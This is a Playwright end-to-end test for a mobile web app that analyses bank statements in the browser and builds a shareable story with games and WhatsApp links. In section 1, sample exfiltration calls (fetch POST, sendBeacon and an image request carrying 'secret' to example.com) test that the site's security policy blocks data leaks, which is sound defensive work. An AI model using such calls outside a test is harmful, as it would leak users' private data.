"""End-to-end check of the built site in a phone-sized Chromium.

Usage: python3 test/e2e.py http://localhost:4173/ test/fixtures shots/
"""
import sys
from pathlib import Path
from playwright.sync_api import sync_playwright

BASE, FIX, SHOTS = sys.argv[1], Path(sys.argv[2]), Path(sys.argv[3])
SHOTS.mkdir(parents=True, exist_ok=True)
EXPECT_PAYMENTS, EXPECT_SPENT = 292, 48539

results = []


def check(name, ok, detail=""):
    results.append((name, ok, detail))
    print(("PASS " if ok else "FAIL ") + name + (f"  ({detail})" if detail else ""))


with sync_playwright() as p:
    browser = p.chromium.launch()
    ctx = browser.new_context(viewport={"width": 390, "height": 844}, device_scale_factor=2, is_mobile=True, has_touch=True)
    page = ctx.new_page()
    errors, requests_after_load = [], []
    page.on("pageerror", lambda e: errors.append(str(e)))
    page.on("console", lambda m: m.type == "error" and errors.append(m.text))

    page.goto(BASE)
    page.wait_for_load_state("networkidle")
    page.screenshot(path=str(SHOTS / "00-home.png"))
    page.on("request", lambda r: requests_after_load.append(r.url))

    # 1) The page cannot send data anywhere.
    blocked = page.evaluate("""async () => {
        try { await fetch('https://example.com/x', {method:'POST', body:'secret'}); return false; }
        catch (e) { return true; }
    }""")
    check("fetch to another site is blocked", blocked)
    beacon = page.evaluate("""() => new Promise((res) => {
        const seen = new Set();
        document.addEventListener('securitypolicyviolation', (e) => seen.add(e.blockedURI));
        try { navigator.sendBeacon('https://example.com/b', 'x'); } catch (e) { seen.add('beacon-threw'); }
        const img = new Image(); img.src = 'https://example.com/leak.gif?d=secret';
        setTimeout(() => res([...seen].join(' ')), 800);
    })""")
    check("sendBeacon is blocked by the security policy", "example.com/b" in beacon or "beacon-threw" in beacon, beacon)
    check("image leak to another site is blocked", "leak.gif" in beacon, beacon)
    errors.clear()

    # 2) Landing page: both buttons above the fold, guide, predict-yourself, airplane badge.
    page.goto(BASE)
    page.wait_for_timeout(1500)
    for sel in ['.actions label[for="file"]', "#sample"]:
        box = page.locator(sel).bounding_box()
        check(f"{sel} is visible without scrolling", box and box["y"] + box["height"] <= 844, str(box))
    # Preview deck: swipe the front card away, tap to flip it.
    front = lambda: page.eval_on_selector('.deck .mini[data-pos="0"]', "e => e.dataset.k")
    before = front()
    page.eval_on_selector(".deck", "e => e.scrollIntoView({block: 'center'})")
    page.wait_for_timeout(300)
    deck = page.locator(".deck").bounding_box()
    cx, cy = deck["x"] + deck["width"] / 2, deck["y"] + deck["height"] / 2
    page.mouse.move(cx, cy)
    page.mouse.down()
    for step in range(1, 9):
        page.mouse.move(cx - step * 22, cy)
    page.mouse.up()
    page.wait_for_timeout(600)
    check("deck: swiping throws the front card to the back", front() != before, f"{before} -> {front()}")
    page.mouse.click(cx, cy)
    page.wait_for_timeout(500)
    check("deck: tapping flips the front card", page.locator('.deck .mini[data-pos="0"].flipped').count() == 1)
    check("bold font (Baloo 2 800) loads", page.evaluate("document.fonts.ready.then(() => document.fonts.check('800 16px \"Baloo 2\"'))"))
    page.click('[data-guide="gpay"]')
    check("statement guide switches to Google Pay", "Get statement" in page.text_content(".steps"))
    page.click('[data-guide="hdfc"]')
    check("statement guide has HDFC steps", "Get Statement" in page.text_content(".steps"))
    for t in page.locator(".steps .tick").all():
        t.click()
    page.wait_for_timeout(600)
    w = page.evaluate("(() => { const b = document.querySelector('.progress'); return document.querySelector('.progress i').offsetWidth / b.clientWidth })()")
    check("ticking all 3 steps fills the progress bar", w > 0.97, str(w))
    ctx.set_offline(True)
    page.wait_for_timeout(300)
    check("airplane badge turns on when offline", "offline" in page.get_attribute(".airplane", "class"))
    ctx.set_offline(False)
    page.wait_for_timeout(300)
    check("airplane badge turns off when back online", "offline" not in page.get_attribute(".airplane", "class"))
    page.click('[data-persona="midnight"]')
    check("predict: chip is selected", page.get_attribute('[data-persona="midnight"]', "aria-pressed") == "true")
    page.click("#sample")
    page.wait_for_selector(".card.active")
    verdict = page.text_content(".guess-line") or ""
    check("predict: sample data doesn't score the prediction", "doesn't count" in verdict, verdict)
    page.click(".close")
    page.wait_for_selector("#sample")
    page.click('[data-persona="midnight"]')  # unpick, so later runs have no verdict
    check("predict: chip can be unpicked", page.get_attribute('[data-persona="midnight"]', "aria-pressed") == "false")

    # 3) Each statement layout parses to the right totals.
    for f in ["bank-a.csv", "bank-b.xlsx", "bank-c.pdf", "app-d-locked.pdf"]:
        page.goto(BASE)
        page.set_input_files("#file", str(FIX / f))
        if "locked" in f:
            page.wait_for_selector(".sheet input", timeout=20000)
            page.fill(".sheet input", "wrong-pass")
            page.click(".sheet button[type=submit]")
            page.wait_for_selector(".hint-wrong", timeout=20000)
            check(f"{f}: wrong password is caught", True)
            page.fill(".sheet input", "kunal1234")
            page.click(".sheet button[type=submit]")
        page.wait_for_selector(".card.active", timeout=30000)
        pays = int(page.get_attribute('.card[data-i="0"] [data-count]', "data-count"))
        spent = int(page.get_attribute('.card[data-i="1"] [data-count]', "data-count"))
        ids = page.eval_on_selector_all(".card", "els => els.length")
        check(f"{f}: payments", pays == EXPECT_PAYMENTS, f"got {pays}")
        check(f"{f}: spent", abs(spent - EXPECT_SPENT) <= 1, f"got {spent}")
        top = page.text_content('.card .big.name')
        check(f"{f}: top merchant", top.strip() == "Raghu Tea Stall", f"got {top!r}, {ids} cards")

    # 4) Sample story: walk every card and screenshot it.
    page.goto(BASE)
    page.click("#sample")
    page.wait_for_selector(".card.active")
    n = page.eval_on_selector_all(".card", "els => els.length")
    for i in range(n):
        page.wait_for_timeout(1300)
        page.screenshot(path=str(SHOTS / f"{i + 1:02d}-card.png"))
        if i < n - 1:
            page.keyboard.press("ArrowRight")  # cards now hold games, so don't tap their middle
    page.wait_for_function("document.querySelector('.share-preview')?.src?.startsWith('blob:')", timeout=10000)
    page.wait_for_timeout(500)
    page.screenshot(path=str(SHOTS / f"{n:02d}-card.png"))
    wa = page.get_attribute(".card.active a.btn-whatsapp", "href") or ""
    from urllib.parse import unquote
    check("WhatsApp button opens WhatsApp with the link", wa.startswith("https://wa.me/?text=") and "insights-wrapped" in unquote(wa), wa[:80])
    check("WhatsApp message names the personality, no money", "Devotee" in unquote(wa) and "₹" not in unquote(wa), unquote(wa))
    # Save the share image itself
    with page.expect_download() as dl:
        page.click('[data-act="save"]')
    dl.value.save_as(str(SHOTS / "share-card.png"))
    check("share image downloads", (SHOTS / "share-card.png").stat().st_size > 50000)

    # 5) Back navigation
    page.mouse.click(40, 500)
    page.wait_for_timeout(300)
    active = page.get_attribute(".card.active", "data-i")
    check("tap left goes back", active == str(n - 2), f"active={active}")

    # 6) Small and sideways phones
    for (w, h, name) in [(320, 568, "iPhone SE"), (844, 390, "landscape")]:
        small = browser.new_context(viewport={"width": w, "height": h}, is_mobile=True, has_touch=True)
        sp = small.new_page()
        sp.goto(BASE)
        sp.wait_for_timeout(1500)
        box = sp.locator('.actions label[for="file"]').bounding_box()
        check(f"{name}: main button above the fold", box["y"] + box["height"] <= h, str(box))
        if name == "iPhone SE":
            sb = sp.locator("#sample").bounding_box()
            check(f"{name}: sample button above the fold", sb["y"] + sb["height"] <= h, str(sb))
            sw = sp.evaluate("document.documentElement.scrollWidth")
            check(f"{name}: no sideways scrolling", sw <= w, f"scrollWidth={sw}")
            sp.click('[data-persona="midnight"]')
            sp.click("#sample")
            sp.wait_for_selector(".card.active")
            for _ in range(20):
                sp.keyboard.press("ArrowRight")
            sp.wait_for_function("document.querySelector('.share-preview')?.src?.startsWith('blob:')", timeout=10000)
            sp.wait_for_timeout(1500)
            fh = sp.locator(".share-frame").bounding_box()["height"]
            check(f"{name}: share preview keeps its size", fh > 120, f"height={fh}")
            sp.click('[data-act="restart"]')
            sp.wait_for_selector("#sample", timeout=5000)
            check(f"{name}: 'Start over' on the last card can be reached and works", True)
        small.close()

    # 7) A vertical touch-scroll that starts on the deck must not throw a card.
    tc = browser.new_context(viewport={"width": 390, "height": 844}, is_mobile=True, has_touch=True)
    tp = tc.new_page()
    tp.goto(BASE)
    tp.wait_for_timeout(1500)
    tp.eval_on_selector(".deck", "e => e.scrollIntoView({block: 'center'})")
    tp.wait_for_timeout(300)
    db = tp.locator(".deck").bounding_box()
    x, y = db["x"] + db["width"] / 2, db["y"] + db["height"] / 2
    before_k = tp.eval_on_selector('.deck .mini[data-pos="0"]', "e => e.dataset.k")
    cdp = tc.new_cdp_session(tp)
    cdp.send("Input.dispatchTouchEvent", {"type": "touchStart", "touchPoints": [{"x": x, "y": y}]})
    for i in range(1, 12):
        cdp.send("Input.dispatchTouchEvent", {"type": "touchMove", "touchPoints": [{"x": x, "y": y - i * 25}]})
    cdp.send("Input.dispatchTouchEvent", {"type": "touchEnd", "touchPoints": []})
    tp.wait_for_timeout(700)
    after_k = tp.eval_on_selector('.deck .mini[data-pos="0"]', "e => e.dataset.k")
    check("scrolling over the deck doesn't throw a card", before_k == after_k, f"{before_k} -> {after_k}")
    tc.close()

    # 8) Stage 2: teaser lines, slot-machine reveal, confetti and money rain,
    #    sound toggle, vibration, and a share button on every shareable card.
    sc = browser.new_context(viewport={"width": 390, "height": 844}, is_mobile=True, has_touch=True)
    sc.add_init_script("window.__buzz = []; navigator.vibrate = (p) => { window.__buzz.push(p); return true; };")
    s2 = sc.new_page()
    s2.on("pageerror", lambda e: errors.append(str(e)))
    s2.goto(BASE)
    s2.wait_for_timeout(800)
    s2.click("#sample")
    s2.wait_for_selector(".loading .status")
    teaser = s2.text_content(".loading .status") or ""
    check("teaser: first loading line comes from the data", "payments" in teaser and any(c.isdigit() for c in teaser), teaser)
    s2.wait_for_selector(".card.active", timeout=15000)
    check("sound: off by default", s2.get_attribute(".sound", "aria-pressed") == "false")
    s2.click(".sound")
    check("sound: can be turned on", s2.get_attribute(".sound", "aria-pressed") == "true")
    check("share: the intro card has its own share button", s2.locator(".card.active .card-share").count() == 1)
    from urllib.parse import unquote
    iw = unquote(s2.get_attribute(".card.active a.card-wa", "href") or "")
    check("whatsapp: intro card has its own WhatsApp message", iw.startswith("https://wa.me/?text=") and "payments" in iw and "insights-wrapped" in iw and "₹" not in iw, iw)
    s2.keyboard.press("ArrowRight")
    s2.wait_for_timeout(400)
    mw = unquote(s2.get_attribute(".card.active a.card-wa", "href") or "")
    check("whatsapp: money card shares its month, no amount", "month" in mw and "₹" not in mw, mw)
    every = s2.evaluate("[...document.querySelectorAll('.card')].filter(c => !c.querySelector('.card-share, [data-act=share]') || !c.querySelector('.card-wa, [data-whatsapp]')).map(c => c.dataset.id)")
    check("share: every card has Share and WhatsApp", not every, f"missing on {every}")
    rupee_pieces = s2.evaluate("[...document.querySelectorAll('.fx-piece')].filter(e => e.textContent.includes('₹')).length")
    check("money rain falls on the money card", rupee_pieces >= 10, f"{rupee_pieces} pieces")
    s2.evaluate("(() => { for (let k = 0; k < 20; k++) { const c = document.querySelector('.card.active'); if (c.dataset.id === 'chai') break; document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); } })()")
    s2.wait_for_timeout(400)
    check("share: reached the chai card", s2.get_attribute(".card.active", "data-id") == "chai")
    cw = unquote(s2.get_attribute(".card.active a.card-wa", "href") or "")
    check("whatsapp: chai card message is about chai", "chai" in cw.lower() and "₹" not in cw, cw)
    with s2.expect_download() as dl:
        s2.click(".card.active .card-share")
    dl.value.save_as(str(SHOTS / "share-chai.png"))
    check("share: the chai card saves its own image", (SHOTS / "share-chai.png").stat().st_size > 30000)
    s2.evaluate("""(() => {
        window.__slot = [];
        const el = document.querySelector('.persona-name');
        new MutationObserver(() => window.__slot.push(el.textContent)).observe(el, { childList: true, characterData: true, subtree: true });
    })()""")
    s2.evaluate("(() => { for (let k = 0; k < 30; k++) document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); })()")
    s2.wait_for_selector(".persona-name.landed", timeout=6000)
    spun = s2.evaluate("new Set(window.__slot).size")
    final = s2.evaluate("document.querySelector('.persona-name').textContent.trim()")
    expect = s2.get_attribute(".persona-name", "data-final")
    check("slot machine spins through several names", spun >= 4, f"{spun} names")
    check("slot machine lands on the right personality", final == expect, f"{final!r} vs {expect!r}")
    check("confetti on the reveal", s2.locator(".fx-piece").count() >= 20)
    check("vibration on the reveal (Android)", s2.evaluate("window.__buzz.length") >= 1)
    s2.screenshot(path=str(SHOTS / "stage2-reveal.png"))
    sc.close()

    rc = browser.new_context(viewport={"width": 390, "height": 844}, reduced_motion="reduce")
    r2 = rc.new_page()
    r2.goto(BASE)
    r2.click("#sample")
    r2.wait_for_selector(".card.active", timeout=15000)
    r2.evaluate("(() => { for (let k = 0; k < 30; k++) document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); })()")
    r2.wait_for_timeout(300)
    rn = r2.evaluate("document.querySelector('.persona-name').textContent.trim()")
    check("reduced motion: name shown at once, no spin", rn == r2.get_attribute(".persona-name", "data-final"), rn)
    check("reduced motion: no confetti or money rain", r2.locator(".fx-piece").count() == 0)
    rc.close()

    # 9) Stage 3: games and charts inside the story.
    gc = browser.new_context(viewport={"width": 390, "height": 844}, device_scale_factor=2, is_mobile=True, has_touch=True)
    g = gc.new_page()
    g.on("pageerror", lambda e: errors.append(str(e)))
    g.goto(BASE)
    g.click("#sample")
    g.wait_for_selector(".card.active", timeout=15000)

    def goto_card(cid):
        g.evaluate("""(cid) => { for (let k = 0; k < 30; k++) {
            if (document.querySelector('.card.active').dataset.id === cid) return;
            document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); } }""", cid)
        g.wait_for_timeout(500)
        return g.get_attribute(".card.active", "data-id") == cid

    # Guess first, then the real number and a self-awareness score.
    check("guess: intro asks for a guess", g.locator(".card.active input.guess-input").count() == 1)
    check("guess: real number hidden until locked", g.locator(".card.active .big.held").count() == 1)
    g.eval_on_selector(".card.active input.guess-input", "e => { e.value = 1000; e.dispatchEvent(new Event('input', {bubbles: true})); }")
    g.click(".card.active .guess-lock")
    g.wait_for_selector(".card.active .score", timeout=3000)
    score = g.text_content(".card.active .score") or ""
    check("guess: self-awareness score shown", "%" in score and "1,000" in score, score)
    check("guess: tapping the game didn't skip the card", g.get_attribute(".card.active", "data-id") == "intro")
    g.wait_for_timeout(1500)
    check("guess: real number revealed", g.locator(".card.active .big.held").count() == 0)

    # Scratch card on the money card.
    check("scratch: reached money card", goto_card("spent"))
    check("scratch: amount is covered", g.locator(".card.active canvas.scratch").count() == 1)
    cb = g.locator(".card.active canvas.scratch").bounding_box()
    for row in range(6):
        y = cb["y"] + 8 + row * (cb["height"] - 16) / 5
        g.mouse.move(cb["x"] + 4, y)
        g.mouse.down()
        g.mouse.move(cb["x"] + cb["width"] - 4, y, steps=12)
        g.mouse.up()
    g.wait_for_timeout(700)
    check("scratch: scratching reveals the amount", g.locator(".card.active.scratched").count() == 1)
    check("scratch: still on the money card after scratching", g.get_attribute(".card.active", "data-id") == "spent")

    # Heatmap, money clock, race.
    check("heatmap: card exists", goto_card("heatmap"))
    cells = g.locator(".card.active .heat i").count()
    check("heatmap: a square for every day", cells >= 365, f"{cells} squares")
    check("clock: card exists", goto_card("clock"))
    check("clock: 24 hours drawn", g.locator(".card.active .clock .h").count() == 24)
    peak = g.text_content(".card.active .lead") or ""
    check("clock: names the busiest hour", "am" in peak or "pm" in peak, peak)
    check("race: card exists", goto_card("race"))
    check("race: five lanes", g.locator(".card.active .race .lane").count() == 5)
    g.wait_for_selector(".card.active .race.done", timeout=8000)
    leader = (g.text_content(".card.active .race .lane.lead .who") or "").strip()
    check("race: the leader at the end is the #1", leader == "Raghu Tea Stall", leader)

    # This or that.
    check("versus: card exists", goto_card("versus"))
    check("versus: two choices", g.locator(".card.active .vs button").count() == 2)
    g.locator(".card.active .vs button").first.click()
    g.wait_for_selector(".card.active .vs.answered", timeout=3000)
    check("versus: answer revealed", len((g.text_content(".card.active .vs-verdict") or "").strip()) > 5)
    check("versus: still on the card after choosing", g.get_attribute(".card.active", "data-id") == "versus")

    # Chai pour: hold to fill the cups.
    check("chai: card exists", goto_card("chai"))
    pb = g.locator(".card.active .pour").bounding_box()
    g.mouse.move(pb["x"] + pb["width"] / 2, pb["y"] + pb["height"] / 2)
    g.mouse.down()
    g.wait_for_timeout(1200)
    g.mouse.up()
    filled = g.locator(".card.active .cups svg.full").count()
    check("chai: holding pours chai into cups", filled > 3, f"{filled} cups")
    check("chai: still on the chai card after pouring", g.get_attribute(".card.active", "data-id") == "chai")
    g.screenshot(path=str(SHOTS / "stage3-chai.png"))
    gc.close()

    # Reduced motion: games still work, no waiting on animations.
    rm = browser.new_context(viewport={"width": 390, "height": 844}, reduced_motion="reduce")
    r3 = rm.new_page()
    r3.goto(BASE)
    r3.click("#sample")
    r3.wait_for_selector(".card.active", timeout=15000)
    r3.evaluate("""() => { for (let k = 0; k < 30; k++) {
        if (document.querySelector('.card.active').dataset.id === 'race') return;
        document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); } }""")
    r3.wait_for_timeout(300)
    check("reduced motion: race shows the final standings at once", r3.locator(".card.active .race.done").count() == 1)
    rm.close()

    # Allowed: the page-view pixel (fixed URL, no data). The leak test above is checked separately.
    outside = [u for u in requests_after_load if not u.startswith((BASE, "blob:", "data:", "https://kunalranjan.goatcounter.com/count?p=/insights-wrapped", "https://example.com/leak.gif"))]
    check("no requests left the site during use", not outside, ", ".join(outside[:5]))
    real_errors = [e for e in errors if "Content Security Policy" not in e and "ERR_TUNNEL" not in e]
    check("no page errors", not real_errors, " | ".join(real_errors[:3]))
    browser.close()

failed = [r for r in results if not r[1]]
print(f"\n{len(results) - len(failed)}/{len(results)} checks passed")
sys.exit(1 if failed else 0)
